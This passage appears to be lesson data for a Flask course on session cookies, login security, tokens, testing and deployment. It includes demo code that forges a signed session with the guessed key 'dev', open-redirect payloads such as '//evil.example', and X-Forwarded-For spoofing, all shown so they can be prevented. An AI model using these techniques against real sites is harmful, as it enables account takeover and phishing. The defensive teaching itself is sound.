      c: ["key","The content lies with the visitor: readable, but not changeable. At most 4 KB, only small things."], on: ["cook"], o: {"mem":{"l":"The session","c":["eyJ1c2VyIjo1fQ","base64 decoded, without any key","{\"user\":5}"],"hl":[2]}},
      f: [["cook","mem","good","base64 decoded, without any key"]], note: "session[\"user\"] = member.id", m: ["eyJ1c2VyIjo1fQ","base64 decoded, without any key","{\"user\":5}"] },
    { tag: "PROBLEM", n: "Traps", h: "Why does the saw disappear from the basket?", 
      p: ["`session[\"basket\"].append(\"saw\")` has no effect: with the next click only the drill is there. Flask writes the cookie only if the session was **changed**, and it notices `session[\"basket\"] = …`, but not a change inside of the list. The remedy: assign anew, `session[\"basket\"] = [*session[\"basket\"], \"saw\"]`, or set `session.modified = True`. JSON leaves its traces as well. A key such as `7` comes back as `\"7\"`; Flask’s own format at least keeps tuples and dates.",
          "The second trap is the logout. `session.clear()` deletes the cookie in **this** browser. But whoever has copied the old cookie can go on using it, because the signature is still right and the server remembers nothing. The same with a changed password: the other devices stay logged in. The third: two requests at the same time, both change the session, and the last cookie wins, so one change is lost. If this matters to you, the content has to be on the server."],
      c: ["warn","Changes inside are not seen: `session.modified = True`. And a copied cookie survives the logout."], bad: ["cook"], o: {"mem":{"l":"Traps","c":["session[\"basket\"].append(\"saw\")","session.modified is False","no Set-Cookie, the saw is lost"],"hl":[2]}},
      f: [["cook","mem","bad","session.modified is False"]], note: "session[\"basket\"] = [*session.get(\"basket\", []), \"saw\"]", m: ["session[\"basket\"].append(\"saw\")","session.modified is False","no Set-Cookie, the saw is lost"] },
    { tag: "CONCEPT", n: "Login", h: "What happens when Mia sends her password?", 
      p: ["The view reads name and password, finds the member and calls `check_password_hash(member.password, typed)` from Werkzeug, which works with `scrypt`. If the name is unknown, calculate all the same with a dummy hash, or else the shorter time reveals which names exist. The message is the same in both cases: “name or password is wrong”. Then `session.clear()`, `session[\"user\"] = member.id`, and a redirect. The clearing takes care that nothing of the time before the login remains, not the basket of a stranger and no value that somebody planted.",
          "From now on `@bp.before_app_request` loads the member: `g.user = session.get(...)`, one query per request. Look into the **database** each time and do not store the role in the cookie: a member who is blocked at 10:00 must be outside at 10:01. Store only the number, and check each time that this member still exists and is active. A deleted member with a valid cookie is a classic that ends in an error 500."],
      c: ["key","Check the hash, same message for all, clear the session, store only the number, load the member anew each time."], on: ["login"], o: {"mem":{"l":"Login","c":["member blocked at 10:00, cookie valid until January","g.user is loaded from the database","at 10:01 there is no way in"],"hl":[2]}},
      f: [["login","mem","good","g.user is loaded from the database"]], note: "session.clear(); session[\"user\"] = member.id", m: ["member blocked at 10:00, cookie valid until January","g.user is loaded from the database","at 10:01 there is no way in"] },
    { tag: "SOLUTION", n: "login_required", h: "How do you protect a page?", 
      p: ["A decorator of six lines: if `g.user` is None, redirect to the login page, otherwise call the view. Three details decide. `functools.wraps`, so that the endpoints keep their names. The place: **below** `@bp.get`. And the difference between two kinds of clients: a browser gets a redirect with `?next=/loans/4`, so that Mia lands where she wanted to go, and an API gets a 401 as JSON. A phone app cannot do anything with an HTML login page.",
          "For whole areas a hook of the blueprint is safer, as you have seen. The safest is the other way round: everything is closed, and single views are opened with a decorator `@public`, checked in one `before_request` of the app. Then a forgotten decorator locks somebody out, which is noticed at once, and does not let anybody in. For roles there is `@role(\"staff\")`: not logged in gives 401, logged in without the right 403. And whether loan 4 belongs to Mia no decorator knows; the query has to say it."],
      c: ["key","401: who are you? 403: I know you, but no. Closed by default is safer than open by default."], on: ["login"], o: {"mem":{"l":"login_required","c":["a new view, decorator forgotten","open by default: anybody sees it","closed by default: 401, noticed in a minute"],"hl":[2]}},
      f: [["login","mem","good","open by default: anybody sees it"]], note: "@bp.get(\"/loans/<int:id>\")  @login_required  def show(id): …", m: ["a new view, decorator forgotten","open by default: anybody sees it","closed by default: 401, noticed in a minute"] },
    { tag: "CONCEPT", n: "Flask-Login", h: "What does the extension add?", 
      p: ["**Flask-Login** offers the same with more comfort. You write a function with `@login_manager.user_loader` that turns the number into a member or None. The class `Member` inherits `UserMixin`, with `is_authenticated`, `is_active` and `get_id()`. Then there are `login_user(member)`, `logout_user()`, the proxy `current_user` in views and templates, `@login_required`, and “remember me” with a cookie of its own. If nobody is logged in, `current_user` is not None but an `AnonymousUserMixin`, so ask `current_user.is_authenticated`.",
          "A useful trick lies in `get_id()`. It need not return the number: return a random `session_token` that stands in the row of the member. If you change it, all the devices are logged out at once, for example after a new password. Note that Flask-Login does **not** do several things: it checks no passwords, limits no attempts, and knows no roles. Its last version is 0.6.3 from October 2023. That is no reason for alarm, but the 40 lines by hand are quickly understood."],
      c: ["key","`user_loader`, `login_user`, `current_user`, `@login_required`. Passwords, limits and roles stay your job."], on: ["login"], o: {"mem":{"l":"Flask-Login","c":["new password for Mia","session_token in her row is renewed","all old cookies lead to None"],"hl":[2]}},
      f: [["login","mem","good","session_token in her row is renewed"]], note: "@login_manager.user_loader  def load(token): return member_by_token(token)", m: ["new password for Mia","session_token in her row is renewed","all old cookies lead to None"] },
    { tag: "CONCEPT", n: "The settings", h: "Which switches belong to the cookie?", 
      p: ["`SESSION_COOKIE_HTTPONLY` is on: scripts cannot read the cookie. The two others you must set yourself. `SESSION_COOKIE_SECURE = True`: the browser sends it only over HTTPS. On your laptop without HTTPS the login then seems not to work in some browsers, a popular puzzle; so put it into the configuration for production. `SESSION_COOKIE_SAMESITE = \"Lax\"`: it does not go along with POSTs from foreign pages. Leave `SESSION_COOKIE_DOMAIN` alone, otherwise all the subdomains get the cookie.",
          "How long does it live? Without anything else until the browser is closed, which on phones may be never. With `session.permanent = True` it is `PERMANENT_SESSION_LIFETIME`, 31 days by default, and it is extended at every request. Flask also checks the age on the server, by the time in the signature. For a site that lends tools, 14 days are fine. For things that hurt, a new password or a new address, ask for the password once more, however long the session is."],
      c: ["key","HttpOnly is on. Set `Secure` and `SameSite=Lax` yourself. Permanent: 31 days unless you say otherwise."], on: ["cook"], o: {"mem":{"l":"The settings","c":["SESSION_COOKIE_SECURE = True, page over http://","the browser does not send the cookie","“the login does not work”"],"hl":[2]}},
      f: [["cook","mem","good","the browser does not send the cookie"]], note: "app.config.update(SESSION_COOKIE_SECURE=True, SESSION_COOKIE_SAMESITE=\"Lax\")", m: ["SESSION_COOKIE_SECURE = True, page over http://","the browser does not send the cookie","“the login does not work”"] },
    { tag: "PROBLEM", n: "The key", h: "What if `SECRET_KEY = \"dev\"` goes into production?", 
      p: ["Whoever knows the key can write any session: `{\"user\": 1}`, signed, valid, done. There are programs that try out lists of popular keys on a cookie, `dev`, `secret`, `changeme`, and thousands from public repositories. They need no request to your server for it, only one cookie of their own. So the key is a long random value, `python -c \"import secrets; print(secrets.token_hex())\"`, and comes from the environment. If it is missing in production, the app should not start; a default value is worse than a crash.",
          "The opposite mistake: `app.secret_key = os.urandom(32)` in the code. Then every worker has another key and each start a new one, and Mia is logged out again and again, seemingly by chance. If you want to change the key, since Flask 3.1 there is `SECRET_KEY_FALLBACKS`: sign with the new one and still accept the old one for a while. Use at least 3.1.1, because in 3.1.0 the order was wrong. After a theft do not use it: then everybody has to log in anew."],
      c: ["warn","The key is the whole security. Random, from the environment, the same for all workers, no default value."], bad: ["cook"], o: {"mem":{"l":"The key","c":["SECRET_KEY = \"dev\"","anybody signs {\"user\": 1}","administrator, without a password"],"hl":[2]}},
      f: [["cook","mem","bad","anybody signs {\"user\": 1}"]], note: "app.config[\"SECRET_KEY\"] = os.environ[\"SECRET_KEY\"]   # KeyError is right here", m: ["SECRET_KEY = \"dev\"","anybody signs {\"user\": 1}","administrator, without a password"] },
    { tag: "CONCEPT", n: "On the server", h: "When does the content not belong into the cookie?", 
      p: ["If you want to log somebody out from afar, show “your devices”, or keep more than 4 KB, the cookie contains only a **random number**, and the content lies in Redis or in a table. **Flask-Session** replaces the storage and leaves `session` as it is in your code. The logout deletes the entry, and a copied cookie is worthless. The price: one look into Redis per request, and if Redis is down, nobody is logged in.",
          "Many sites take a middle way without an extension: the signed cookie contains the user and a session number, and the table `login` with device, place and last use says if this number is still valid. As you load the member from the database in each request anyway, one JOIN is enough. After the login the number has to be a new one, or else the attacker plants a known one beforehand and waits until Mia logs in with it. This is called *session fixation*."],
      c: ["key","Logout everywhere, list of devices, much content: number in the cookie, content on the server."], on: ["login"], o: {"mem":{"l":"On the server","c":["Mia loses her phone, clicks “log out” on the laptop","the row in the table is deleted","the cookie on the phone is worthless"],"hl":[2]}},
      f: [["login","mem","good","the row in the table is deleted"]], note: "SESSION_TYPE = \"redis\"   # Flask-Session", m: ["Mia loses her phone, clicks “log out” on the laptop","the row in the table is deleted","the cookie on the phone is worthless"], hub: [["rest","sessions-tokens"]] },
    { tag: "CONCEPT", n: "Tokens", h: "What does the phone app get?", 
      p: ["A native app could keep a cookie too, but usually it sends a header: `Authorization: Bearer …`. Then there is no CSRF, since no browser attaches the header by itself. What is in the token? The simplest and often the best: a random text, `secrets.token_urlsafe(32)`, stored in a table as a SHA-256 value with owner, rights and end. It can be deleted at any moment. For one server with one database that is all you need.",
          "A **JWT** is the counterpart to the signed cookie: content and signature, checked without a query. It pays off when several services have to check it without asking a central place. In return it cannot be called back, so it lives for 15 minutes, and a second, stored token renews it. With **Flask-JWT-Extended** this is `@jwt_required()` and `get_jwt_identity()`. For a website in the browser take the session and not a JWT in `localStorage`, where every foreign script can read it."],
      c: ["key","Browser: session cookie. App with one server: random token in a table. Several services: short JWT plus renewal."], on: ["tok"], o: {"mem":{"l":"Tokens","c":["token stolen","in the table: delete the row","as a JWT: valid until it ends, at most 15 minutes"],"hl":[2]}},
      f: [["tok","mem","good","in the table: delete the row"]], note: "Authorization: Bearer 8Jx…   →   sha256 → token table → member", m: ["token stolen","in the table: delete the row","as a JWT: valid until it ends, at most 15 minutes"], hub: [["rest","jwt"]] },
    { tag: "CASE", n: "The login page", h: "What can go wrong at the door itself?", 
      p: ["Three attacks need no hole in your session. **Guessing**: a program tries leaked passwords, thousands per hour. Limit the attempts by account *and* by address, with growing pauses, for example with Flask-Limiter: `@limiter.limit(\"5 per minute\")`. Do not lock an account for ever, or else Ben locks Mia out on purpose. The counter needs Redis, because in the memory of a worker each one counts for itself. And a second factor makes stolen passwords worthless.",
          "**A foreign target**: `/login?next=https://t00ls.example` leads Mia to a copy of your page after a genuine login, and there “wrong password, please try again”. This is an *open redirect*. Accept for `next` only addresses that begin with one slash; `//evil.example` begins with two and leads away. **Reset links**: they contain a token that lives for an hour and holds once. With `itsdangerous` it can be signed, `URLSafeTimedSerializer`, and if you mix part of the present password hash into it, it is invalid as soon as the password is new."],
      c: ["warn","Limit attempts by account and address, check `next`, let reset links live briefly and hold only once."], bad: ["login"], o: {"mem":{"l":"The login page","c":["next=//evil.example/login","begins with a slash, but with two","leads to a foreign server"],"hl":[2]}},
      f: [["login","mem","bad","begins with a slash, but with two"]], note: "@limiter.limit(\"5 per minute\", key_func=lambda: request.form.get(\"name\", \"\"))", m: ["next=//evil.example/login","begins with a slash, but with two","leads to a foreign server"] },
    { tag: "INTERVIEW", n: "Three questions", h: "What will you be asked about logins?", 
      p: ["“Mia logs out, but her old cookie still works. Is that a bug in Flask?” No, it follows from the design: the server stores nothing, so it cannot forget anything. The answer that convinces names the remedy as well: a stamp or a session number that is compared with the database in each request. “Why do you not store the role in the session, that would save a query?” Because it would be a statement from the past. Whoever loses a right today would keep it until the cookie ends.",
          "“You have found the secret key in the public repository. What do you do?” First a new key, without the old one as a fallback, so that all sessions end. Then you look in the log for logins that nobody made, and for changes by administrators. The key also signed the reset links and CSRF tokens, so these are invalid now, which is right. Only then do you clean the repository, for a key that was once public stays public. Finally the question of how it got there, and a check that finds the next one."],
      c: ["key","Say the reason and the remedy: no memory on the server, data from the past, a public key is lost."], on: ["login"], o: {"mem":{"l":"Three questions","c":["key was in the repository","new key, no fallback","all sessions end, then look at the log"],"hl":[2]}},
      f: [["login","mem","good","new key, no fallback"]], note: "git log -S \"SECRET_KEY\" --oneline   # since when was it in there?", m: ["key was in the repository","new key, no fallback","all sessions end, then look at the log"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Flask’s session is a signed cookie: readable, not changeable, small, and it cannot be called back. Only the number of the member stands in it, and the member is loaded anew each time. The key is random, comes from the environment and is the same for all workers. `Secure` and `SameSite` you set yourself. Changes inside the session have to be announced. Login: check the hash, clear the session, same message, limited attempts, checked `next`.",
          "Ben has given up on the number in the cookie. Mia was logged in on a phone that she lost, and with one click its session was gone. The app holds a token that can be deleted. Protected pages are now closed by default, and a test goes through all the routes and reports each one that answers without a login. This test brings us to the last lesson: how do you test a Flask app as a whole, and what does it need to run for years and not only on your laptop?"],
      c: ["key","Sign, store little, load anew, be able to call back."], on: ["login"], o: {"mem":{"l":"The rules","c":["copied cookie after “log out everywhere”","the number is no longer in the table","401"],"hl":[2]}},
      f: [["login","mem","good","the number is no longer in the table"]], note: "cookie → signature → number → member from the database → g.user", m: ["copied cookie after “log out everywhere”","the number is no longer in the table","401"] },
  ],
  code: { title: 'PYTHON', name: "cookie.py", lib: "Flask 3.1", src: `import base64
from flask import Flask, session
from itsdangerous import URLSafeTimedSerializer

app = Flask("tools")
app.config["SECRET_KEY"] = "dev"

@app.get("/login")
def login(): session["user"], session["basket"] = 5, ["drill"]; return ""
@app.get("/add")
def add(): session["basket"].append("saw"); return ""
@app.get("/add-right")
def add_right(): session["basket"] = [*session["basket"], "saw"]; return ""
@app.get("/me")
def me(): return f"{session.get('user')} {session.get('basket')}"
@app.get("/logout")
def logout(): session.clear(); return ""

mia = app.test_client()
mia.get("/login")
cookie = mia.get_cookie("session").value
content, time, signature = cookie.split(".")
print("anybody can read:  ", base64.urlsafe_b64decode(content + "=="))
mia.get("/add");       print("append:            ", mia.get("/me").text)
mia.get("/add-right"); print("assigned anew:     ", mia.get("/me").text)

ben = app.test_client()
def as_ben(value): ben.set_cookie("session", value); return ben.get("/me").text
print("number changed:    ", as_ben(base64.urlsafe_b64encode(b'{"user":1}').decode().rstrip("=") + f".{time}.{signature}"))
mia.get("/logout")
print("after the logout:  ", mia.get("/me").text, "| copied cookie:", as_ben(cookie))

signer = app.session_interface.get_signing_serializer(app)          # what somebody with the key “dev” can do
print("key was guessed:   ", as_ben(signer.dumps({"user": 1})))

app.config.update(SECRET_KEY="new, long and random", SECRET_KEY_FALLBACKS=["dev"])
print("key changed:       ", as_ben(cookie), "(the old one is still accepted)")
app.config["SECRET_KEY_FALLBACKS"] = []
print("without fallback:  ", as_ben(cookie))`, out: `anybody can read:   b'{"basket":["drill"],"user":5}'
append:             5 ['drill']
assigned anew:      5 ['drill', 'saw']
number changed:     None None
after the logout:   None None | copied cookie: 5 ['drill']
key was guessed:    1 None
key changed:        5 ['drill'] (the old one is still accepted)
without fallback:   None None
` },
  codes: [{ title: 'PYTHON', name: "login.py", lib: "Flask 3.1", src: `import hashlib, secrets
from dataclasses import dataclass, field
from urllib.parse import urlsplit
from flask import Flask, abort, g, redirect, request, session, url_for
from werkzeug.security import check_password_hash, generate_password_hash

FAST = "scrypt:1024:8:1"                                    # only for this demo: the default is 32768:8:1
@dataclass
class Member:
    id: int; name: str; password: str; role: str = "member"; active: bool = True
    stamp: str = field(default_factory=secrets.token_hex)              # new stamp = all devices logged out
MEMBERS = {5: Member(5, "mia", generate_password_hash("drill-77", FAST)), 6: Member(6, "ben", generate_password_hash("x", FAST), "staff")}
TOKENS = {}                                              # sha256 of the token → member
DUMMY = generate_password_hash("nobody", FAST)

app = Flask("tools")
app.config.update(SECRET_KEY=secrets.token_hex(), SESSION_COOKIE_SAMESITE="Lax")

def public(view): view.public = True; return view

@app.before_request
def closed_by_default():
    g.user = None
    if (header := request.headers.get("Authorization", "")).startswith("Bearer "):
        g.user = MEMBERS.get(TOKENS.get(hashlib.sha256(header[7:].encode()).hexdigest()))
    elif member := MEMBERS.get(session.get("user")):                    # fresh from the “database”, each time
        if secrets.compare_digest(member.stamp, session.get("stamp", "")): g.user = member
    if g.user and not g.user.active: g.user = None
    view = app.view_functions.get(request.endpoint)
    if g.user or view is None or getattr(view, "public", False): return
    if request.path.startswith("/api/"): return {"title": "Please log in"}, 401
    return redirect(url_for("login", next=request.full_path.rstrip("?")))

def safe(target):                                        # only a path on this site
    parts = urlsplit(target or "")
    return target if target and target.startswith("/") and not target.startswith(("//", "/\\\\")) and not parts.netloc else "/"

@app.post("/login")
@public
def login():
    member = next((m for m in MEMBERS.values() if m.name == request.form["name"]), None)
    right = check_password_hash(member.password if member else DUMMY, request.form["password"])       # always calculate
    if not (member and right and member.active): return "Name or password is wrong.", 401
    session.clear()
    session["user"], session["stamp"] = member.id, member.stamp
    return redirect(safe(request.args.get("next")), 303)

@app.get("/loans")
def loans(): return f"loans of {g.user.name}"
@app.get("/api/loans")
def api_loans(): return {"loans_of": g.user.name}
@app.get("/admin")
def admin(): return "numbers" if g.user.role == "staff" else abort(403)

def show(name, r): print(f"{name:22} {r.status_code} {r.location or ''}{r.text if not r.location and r.status_code < 402 else ''}".rstrip())
c = app.test_client()
show("not logged in", c.get("/loans?page=2"))
show("the same as an API", c.get("/api/loans"))
show("unknown name", c.post("/login", data={"name": "zoe", "password": "x"}))
show("foreign target", c.post("/login?next=//evil.example", data={"name": "mia", "password": "drill-77"}))
show("logged in", c.get("/loans"))
show("not staff", c.get("/admin"))
MEMBERS[5].stamp = secrets.token_hex()
show("logged out from afar", c.get("/api/loans"))
token = secrets.token_urlsafe(32); TOKENS[hashlib.sha256(token.encode()).hexdigest()] = 5
phone = app.test_client()
show("app with a token", phone.get("/api/loans", headers={"Authorization": f"Bearer {token}"}))
TOKENS.clear()
show("token deleted", phone.get("/api/loans", headers={"Authorization": f"Bearer {token}"}))`, out: `not logged in          302 /login?next=/loans?page%3D2
the same as an API     401 {"title":"Please log in"}
unknown name           401 Name or password is wrong.
foreign target         303 /
logged in              200 loans of mia
not staff              403
logged out from afar   401 {"title":"Please log in"}
app with a token       200 {"loans_of":"mia"}
token deleted          401 {"title":"Please log in"}
` }, { title: 'PYTHON', name: "with_flask_login.py", norun: true, src: `# Flask-Login 0.6 and Flask-Limiter 4 (not run here)
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
from flask_login import LoginManager, UserMixin, current_user, login_required, login_user, logout_user

login_manager = LoginManager()                          # login_manager.init_app(app) in the factory
login_manager.login_view = "members.login"
limiter = Limiter(get_remote_address, storage_uri="redis://…")          # one counter for all workers

class Member(UserMixin, Base):
    …
    session_token: Mapped[str] = mapped_column(unique=True, default=secrets.token_hex)
    def get_id(self): return self.session_token         # new token = logged out everywhere

@login_manager.user_loader
def load(token): return db.session.scalar(db.select(Member).where(Member.session_token == token))

@bp.route("/login", methods=["GET", "POST"])
@limiter.limit("5 per minute", methods=["POST"])
def login():
    form = LoginForm()
    if form.validate_on_submit():
        if member := service.check(form.name.data, form.password.data):
            session.clear()
            login_user(member, remember=form.remember.data)
            return redirect(safe(request.args.get("next")), 303)
        form.password.errors.append("Name or password is wrong.")
    return render_template("members/login.html", form=form)

# config for production
SECRET_KEY = os.environ["SECRET_KEY"]                   # no default value
SESSION_COOKIE_SECURE = REMEMBER_COOKIE_SECURE = True
SESSION_COOKIE_SAMESITE = REMEMBER_COOKIE_SAMESITE = "Lax"
PERMANENT_SESSION_LIFETIME = timedelta(days=14)` }],
  quiz: [["Who can read the content of Flask’s session cookie?",["Only the server","Everybody who has the cookie","Only administrators"],1,"It is signed and not encrypted."],["session[\"basket\"].append(\"saw\") is lost. Why?",["The session is read-only","Flask does not notice a change inside the list","The cookie is too large"],1,"Assign anew or set session.modified = True."],["Why load the member from the database in each request?",["Otherwise a blocked member stays inside until the cookie ends","The cookie may contain no numbers","It is faster"],0,"The cookie is a statement from the past."]],
  cheat: ["Session = JSON + time + signature in the cookie. Readable for everybody, at most 4 KB, cannot be called back.","Changes inside: `session.modified = True` or assign anew.","Login: `check_password_hash` (dummy for unknown names) → `session.clear()` → `session[\"user\"] = id` → 303.","Each request: load the member anew. 401: who are you? 403: not allowed.","`SECRET_KEY` from the environment, random, the same for all workers; change with `SECRET_KEY_FALLBACKS` (3.1.1+).","Set `SESSION_COOKIE_SECURE=True`, `SESSION_COOKIE_SAMESITE=\"Lax\"`. HttpOnly is on. Permanent: 31 days.","Flask-Login: `user_loader`, `login_user`, `current_user.is_authenticated`; random `get_id()` logs out everywhere.","App: `Authorization: Bearer`, random token, stored as SHA-256. `next` only with exactly one slash in front."],
}),
/* == end flask-auth == */
/* == flask-testing-deploy == */
'flask-testing-deploy': lesson({
  min: 34,
  learn: ["Test a Flask app with fixtures, test client and a prepared session","Read the configuration from the environment and stop at mistakes","Run Flask behind Gunicorn and a proxy","Move slow work to Celery without losing or doubling it","Say what `async def` brings in Flask and what it does not, and when Quart fits","Add logs, a health check and a calm shutdown"],
  met: ["Input", "Operation", "Result"],
  boxes: [["test","The tests","check","before the members notice"],["conf","The settings","gear","from outside"],["run","The server","server","workers and proxy"],["work","The worker","clock","mails, reports"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Only on my laptop", h: "What is missing between “it works” and “it runs”?", 
      p: ["The site of the tool library runs with `flask run` on Mia’s laptop. The city wants to use it for all its twelve districts. Ben copies the folder to a server, starts `flask run --debug`, and goes home. During the night somebody finds the debugger: a page with an error shows the source code and offers a Python console. It is protected by a PIN only, and the server stands open to the whole internet. The console may execute any command.",
          "Between a program that works and a service that runs lie a few layers. **Tests** that check the whole app in seconds. **Settings** from outside, so that the same code runs on the laptop and on the server. A real **server** with several workers behind a proxy. A place for **slow work** that nobody should wait for. And eyes: logs, a health check, a report of errors. Flask contains little of all this, but it has a clear place for each one, and that is the factory function from the first lesson."],
      c: ["warn","`flask run` and `--debug` are for your laptop. The debugger executes code for whoever reaches it."], on: ["run"], o: {"mem":{"l":"Only on my laptop","c":["flask run --debug on a server","an error page opens a Python console","strangers execute code"],"hl":[2]}},
      f: [["run","mem","good","an error page opens a Python console"]], note: "gunicorn \"tools:create_app()\"   # and not flask run", m: ["flask run --debug on a server","an error page opens a Python console","strangers execute code"] },
    { tag: "CONCEPT", n: "Test client", h: "How do you test an app without a server?", 
      p: ["`app.test_client()` calls the app directly, without network and port: `client.get(\"/tools\")` runs through routing, hooks, view and error handlers and returns a response with `status_code`, `text`, `json`, `headers`, and `location`. One request takes about a millisecond. The client keeps cookies, so a login lasts, and a second client is a second visitor. A redirect is not followed unless you say `follow_redirects=True`; it is better to check the 303 and its target.",
          "In pytest you need three fixtures: `app` calls `create_app({\"TESTING\": True, …})`, `client` gives `app.test_client()`, and `runner` gives `app.test_cli_runner()` for your commands. `TESTING=True` lets exceptions fly through to the test instead of turning them into a page with 500. That is what you want: the traceback shows the line. If you wish to test the error page itself, switch it off for this one test, with `PROPAGATE_EXCEPTIONS=False`."],
      c: ["key","The client calls the app without a network, keeps cookies, and lets exceptions through with `TESTING`."], on: ["test"], o: {"mem":{"l":"Test client","c":["client.post(\"/loans\", json={\"tool\": 7})","routing, hooks, view, database","201, r.json[\"id\"]"],"hl":[2]}},
      f: [["test","mem","good","routing, hooks, view, database"]], note: "def test_list(client): assert client.get(\"/tools\").status_code == 200", m: ["client.post(\"/loans\", json={\"tool\": 7})","routing, hooks, view, database","201, r.json[\"id\"]"] },
    { tag: "CONCEPT", n: "States", h: "How do you get a test into the right situation?", 
      p: ["Most tests need somebody who is logged in. Going through the login form each time is slow, because the password hash is meant to be slow. Instead write the session directly: `with client.session_transaction() as s: s[\"user\"] = 5`. Or as a fixture `login(5)`. One test for the login form itself remains, of course. If you need `g` or `session` after the request, use `with client:`; then the context remains open until the end of the block.",
          "For the database the pattern of the previous lesson holds: a transaction for each test that is rolled back at the end. Take the **same database** as in production, since SQLite forgives things that PostgreSQL does not. Mails, payments and clocks are replaced at the edge: the factory takes them as parameters, and the test hands in a list that collects the mails. Do not push an application context around the whole test, or `g` stays the same over several requests, and tests become green that should be red."],
      c: ["warn","No open app context around the whole test: otherwise `g` survives from one request to the next."], on: ["test"], o: {"mem":{"l":"States","c":["session_transaction: user = 5","client.get(\"/loans\")","the loans of Mia, without a password hash"],"hl":[2]}},
      f: [["test","mem","good","client.get(\"/loans\")"]], note: "with client.session_transaction() as s: s[\"user\"] = 5", m: ["session_transaction: user = 5","client.get(\"/loans\")","the loans of Mia, without a password hash"] },
    { tag: "SOLUTION", n: "Which tests", h: "What do you check, and what not?", 
      p: ["Three layers have proved themselves. Many tests of the **services** without Flask: rules such as “nobody has more than five tools” need no HTTP. Fewer tests through the **client**, two to four per address: the normal case, not logged in, foreign object, wrong input. And a handful of tests that go through **all routes** by themselves. With `app.url_map.iter_rules()` you find each address, call it without a login and compare with a short list of public ones. The forgotten decorator no longer has a chance.",
          "Do not test Flask itself, and do not compare whole HTML pages: every new comma would break the test. Look for the one thing that matters, a name, a number, a link. For a JSON interface on the other hand compare the whole answer, since other people depend on its form. Check the number of queries as well, for the N+1 problem returns quietly. And each error that a member has reported first becomes a test that fails, and then it is repaired."],
      c: ["key","Many tests of the rules, few per address, and some that go over all routes by themselves."], on: ["test"], o: {"mem":{"l":"Which tests","c":["a new view without a login check","test over url_map calls it anonymously","200 is not in the list: red"],"hl":[2]}},
      f: [["test","mem","good","test over url_map calls it anonymously"]], note: "for rule in app.url_map.iter_rules(): …", m: ["a new view without a login check","test over url_map calls it anonymously","200 is not in the list: red"] },
    { tag: "CONCEPT", n: "Settings", h: "Where do the settings come from?", 
      p: ["The same code runs everywhere, only the **environment** differs. `app.config.from_prefixed_env(\"TOOLS\")` takes all variables that begin with `TOOLS_`: `TOOLS_MAX_LOANS=5` becomes `config[\"MAX_LOANS\"]`. The values are read as JSON, so `5` is a number and `true` a bool; two underscores lead into dicts, `TOOLS_DB__POOL=10`. That has a trap: a secret key made of digits only becomes a number, and the first signature then fails. Names and passwords that look like a number need quotation marks inside the value.",
          "Order in the factory: first default values, then the environment, and last what the test hands in. Then **check at the start**: is the database address there, is the key long enough, is `MAX_LOANS` a positive number? If not, the app stops with a clear sentence. That is much better than an error at three in the morning in the one view that needs the value. On the laptop `flask run` reads a file `.env` if `python-dotenv` is installed; this file does not belong in the repository."],
      c: ["key","Defaults, then environment, then test. Check everything at the start and stop with a clear sentence."], on: ["conf"], o: {"mem":{"l":"Settings","c":["TOOLS_SECRET_KEY=123456","read as JSON: a number","the first session fails with an error"],"hl":[2]}},
      f: [["conf","mem","good","read as JSON: a number"]], note: "app.config.from_prefixed_env(\"TOOLS\")", m: ["TOOLS_SECRET_KEY=123456","read as JSON: a number","the first session fails with an error"] },
    { tag: "CONCEPT", n: "The server", h: "What does Gunicorn do that `flask run` does not?", 
      p: ["Flask is a function that turns a request into a response (WSGI). Somebody has to accept connections and call it: **Gunicorn**, or uWSGI, or **Waitress** on Windows. `gunicorn -w 4 --threads 8 \"tools:create_app()\"` starts four processes with eight threads each, so 32 requests at the same time. Processes use several cores, threads wait together for the database. A worker that hangs longer than the `timeout` is replaced; with `--max-requests 1000 --max-requests-jitter 100` each one renews itself from time to time, which hides small memory leaks.",
          "In front stands a **proxy** such as Nginx or Caddy, or the load balancer of the cloud. It does HTTPS, delivers static files, and holds slow clients at a distance: somebody on a train who sends one byte per second must not occupy a worker. How many workers? Begin with two per core, measure, and do the sum for the database: 4 processes with 8 threads need up to 32 connections, and with three servers it is 96. PostgreSQL allows 100 by default."],
      c: ["key","Gunicorn: processes for cores, threads for waiting. In front of it a proxy for HTTPS and slow clients."], on: ["run"], o: {"mem":{"l":"The server","c":["3 servers · 4 processes · 8 threads","96 requests at the same time","up to 96 database connections"],"hl":[2]}},
      f: [["run","mem","good","96 requests at the same time"]], note: "gunicorn -w 4 --threads 8 --timeout 30 \"tools:create_app()\"", m: ["3 servers · 4 processes · 8 threads","96 requests at the same time","up to 96 database connections"] },
    { tag: "PROBLEM", n: "Behind the proxy", h: "Why do all members suddenly have the same address?", 
      p: ["Behind the proxy `request.remote_addr` is always the proxy, `request.scheme` is `http`, and `url_for(..., _external=True)` writes links with `http://` into the mails. The limit “five attempts per address” now holds for all the members together. The proxy hands on the real values in headers: `X-Forwarded-For`, `X-Forwarded-Proto`, `X-Forwarded-Host`. The middleware **ProxyFix** from Werkzeug takes them over: `app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1)`.",
          "The number says **how many proxies** you trust. That matters, because anybody can send such headers. In `X-Forwarded-For: 6.6.6.6, 9.9.9.9` the visitor made up the first value, and your proxy appended the second. With `x_for=1` the last one counts, the right one. With too high a number an attacker chooses the address and gets round each limit. And without a proxy in front ProxyFix does not belong there at all. So count along the way: a load balancer and Nginx make two."],
      c: ["warn","Trust exactly as many proxies as you have. The first values in the header may be made up."], bad: ["run"], o: {"mem":{"l":"Behind the proxy","c":["X-Forwarded-For: 6.6.6.6, 9.9.9.9","x_for=1: the last value counts","9.9.9.9, and not the invented one"],"hl":[2]}},
      f: [["run","mem","bad","x_for=1: the last value counts"]], note: "app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1)", m: ["X-Forwarded-For: 6.6.6.6, 9.9.9.9","x_for=1: the last value counts","9.9.9.9, and not the invented one"] },
    { tag: "CONCEPT", n: "Celery", h: "Who sends the mails while Mia goes on clicking?", 
      p: ["A mail takes two seconds, the annual report a minute. Such work goes into a queue, and a process of its own does it. With **Celery** you write `@shared_task def remind(loan_id): …` and call `remind.delay(4)`. The arguments travel as JSON through Redis or RabbitMQ, so pass on the **number**, not the object: until the worker gets to it, the loan may have changed. The factory creates the Celery app, and a class `FlaskTask` puts `with app.app_context():` around every task, so that `db.session` and `config` work.",
